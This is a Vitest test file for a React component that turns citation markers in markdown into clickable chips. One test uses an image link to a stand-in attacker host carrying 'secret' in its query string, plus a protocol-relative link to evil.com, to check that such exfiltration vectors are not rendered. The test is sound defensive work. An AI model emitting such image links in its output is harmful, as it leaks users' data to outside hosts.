// @vitest-environment jsdom
import { cleanup, render, screen } from "@testing-library/react";
import { afterEach, describe, expect, it, vi } from "vitest";
import { MarkdownText } from "./markdown-text";

afterEach(cleanup);

const src = (marker: string) => ({
  marker,
  chunk_id: "k",
  document_id: "d",
  filename: "f.md",
  start_char: 0,
  end_char: 1,
});

describe("MarkdownText", () => {
  it("renders chips for text markers but leaves code untouched", () => {
    const { container } = render(
      <MarkdownText
        text={"Claim [c1, c2] and `[c3]`\n\n```\n[c4]\n```"}
        sources={{ c1: src("c1"), c2: src("c2") }}
        activeMarker={null}
        onOpenSource={vi.fn()}
      />,
    );
    expect(screen.getAllByRole("button").map((b) => b.textContent)).toEqual(["c1", "c2"]);
    const codes = Array.from(container.querySelectorAll("code")).map((c) => c.textContent?.trim());
    expect(codes).toEqual(["[c3]", "[c4]"]);
  });
  it("drops commas between chips only", () => {
    const text = "A, b [c1], [c2],[c1], and [c2], done `[c1], [c2]`\n\n```\n[c1], [c2]\n```";
    const { container } = render(
      <MarkdownText
        text={text}
        sources={{ c1: src("c1"), c2: src("c2") }}
        activeMarker={null}
        onOpenSource={vi.fn()}
      />,
    );
    expect(container.querySelector("p")?.textContent).toBe("A, b c1 c2 c1, and c2, done [c1], [c2]");
    expect(container.querySelector("pre")?.textContent?.trim()).toBe("[c1], [c2]");
  });
  it("does not render images (exfiltration) or protocol-relative links", () => {
    const { container } = render(
      <MarkdownText
        text={"![x](https://attacker.example/?q=secret) [a](//evil.com) <b>raw</b>"}
        sources={{}}
        activeMarker={null}
        onOpenSource={vi.fn()}
      />,
    );
    expect(container.querySelector("img")).toBeNull();
    expect(container.querySelector("b")).toBeNull();
    expect(container.querySelector('a[href^="//"]')).toBeNull();
  });
});
